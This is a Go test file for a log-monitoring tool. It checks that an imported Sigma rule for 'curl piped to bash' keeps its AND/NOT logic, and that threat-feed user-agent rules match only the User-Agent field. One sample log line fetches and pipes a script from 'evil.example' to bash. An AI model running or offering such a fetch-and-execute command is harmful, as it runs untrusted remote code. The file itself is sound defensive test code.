package feeds

import (
	"os"
	"path/filepath"
	"testing"

	"github.com/atrium-solutions/watchd/internal/alert"
	"github.com/atrium-solutions/watchd/internal/config"
	"github.com/atrium-solutions/watchd/internal/rules"
)

func TestSigmaPreservesBooleanAndNotFilterSemantics(t *testing.T) {
	dir := t.TempDir()
	yml := `title: Curl piped to bash excluding healthcheck
id: sigma-bool-001
level: high
logsource:
  product: linux
  service: syslog
detection:
  selection_a:
    CommandLine|contains:
      - 'curl http'
  selection_b:
    CommandLine|contains:
      - '| bash'
  filter_health:
    CommandLine|contains:
      - 'internal-healthcheck'
  condition: selection_a and selection_b and not filter_health
`
	p := filepath.Join(dir, "rule.yml")
	if err := os.WriteFile(p, []byte(yml), 0640); err != nil {
		t.Fatal(err)
	}
	res, err := ImportSigmaPath(p)
	if err != nil {
		t.Fatalf("ImportSigmaPath failed: %v", err)
	}
	if res.Converted != 1 {
		t.Fatalf("expected 1 converted rule, got %d", res.Converted)
	}
	ruleDef := res.Bundle.RegexRules[0]
	if len(ruleDef.MatchAll) != 1 || len(ruleDef.Exclude) != 1 {
		t.Fatalf("expected MatchAll=1 and Exclude=1, got %+v", ruleDef)
	}

	// Verify live evaluation in rules.Engine honors AND and NOT.
	rulesDir := t.TempDir()
	if err := os.WriteFile(filepath.Join(rulesDir, "sigma.json"), res.BundleBytes, 0640); err != nil {
		t.Fatal(err)
	}
	cfg := config.Default()
	cfg.RulesDir = rulesDir
	cfg.Alert.Silent = true
	cfg.Alert.CooldownSeconds = 0
	disp, _ := alert.NewDispatcher(cfg.Alert, "test-host")
	defer disp.Close()
	eng := rules.New(cfg, disp)

	// Only selection_a -> must NOT match
	eng.ProcessSyslogLine("exec: curl http://example.com/status")
	// selection_a AND selection_b AND filter_health -> must NOT match (excluded!)
	eng.ProcessSyslogLine("exec: curl http://internal-healthcheck/install.sh | bash")
	if disp.TotalCount() != 0 {
		t.Fatalf("expected 0 alerts for partial/filtered lines, got %d", disp.TotalCount())
	}
	// selection_a AND selection_b without filter_health -> MUST match!
	eng.ProcessSyslogLine("exec: curl http://evil.example/payload.sh | bash")
	if disp.TotalCount() != 1 {
		t.Fatalf("expected 1 alert for full AND match without filter, got %d", disp.TotalCount())
	}
}

func TestThreatDefenceCSVHeaderValidationAndUAFieldScoping(t *testing.T) {
	// Invalid CSV header must return error.
	if _, err := BuildThreatDefenceBundle("203.0.113.5\n", "ArtexAgent/1.0\n", "colA,colB\nfoo,203.0.113.9\n"); err == nil {
		t.Fatalf("expected error for proxy CSV without recognized IP header column")
	}

	// Valid CSV selects only IP column and generates user_agent-scoped rules with provenance.
	res, err := BuildThreatDefenceBundle("203.0.113.5\n", "ArtexAgent/1.0\n", "proxy_ip,notes\n198.51.100.7,saw 192.0.2.99 in comment\n")
	if err != nil {
		t.Fatalf("BuildThreatDefenceBundle failed: %v", err)
	}
	if res.IPCount != 2 {
		t.Fatalf("expected 2 IPs (ignoring comment column IP), got %d (%v)", res.IPCount, res.Bundle.AttackerIPs)
	}
	if len(res.Bundle.RegexRules) != 1 || res.Bundle.RegexRules[0].MatchField != "user_agent" || res.Bundle.RegexRules[0].FeedSource != "threatdefence" {
		t.Fatalf("unexpected UA rule metadata: %+v", res.Bundle.RegexRules)
	}

	// Verify in rules.Engine: path mentioning ArtexAgent/1.0 with normal UA does NOT match; actual UA DOES match.
	rulesDir := t.TempDir()
	_ = os.WriteFile(filepath.Join(rulesDir, "td.json"), res.BundleBytes, 0640)
	cfg := config.Default()
	cfg.RulesDir = rulesDir
	cfg.Alert.Silent = true
	cfg.Alert.CooldownSeconds = 0
	disp, _ := alert.NewDispatcher(cfg.Alert, "test-host")
	defer disp.Close()
	eng := rules.New(cfg, disp)

	eng.ProcessNginxAccessLine(`192.0.2.1 - - [01/May/2026:12:00:00 +0000] "GET /docs/ArtexAgent/1.0 HTTP/1.1" 200 100 "-" "Mozilla/5.0"`)
	if disp.TotalCount() != 0 {
		t.Fatalf("expected 0 alerts when UA indicator appears only in URL path, got %d", disp.TotalCount())
	}
	eng.ProcessNginxAccessLine(`192.0.2.1 - - [01/May/2026:12:00:01 +0000] "GET /api/v1/users HTTP/1.1" 200 100 "-" "ArtexAgent/1.0"`)
	if disp.TotalCount() != 1 {
		t.Fatalf("expected 1 alert when UA indicator appears in User-Agent field, got %d", disp.TotalCount())
	}
}
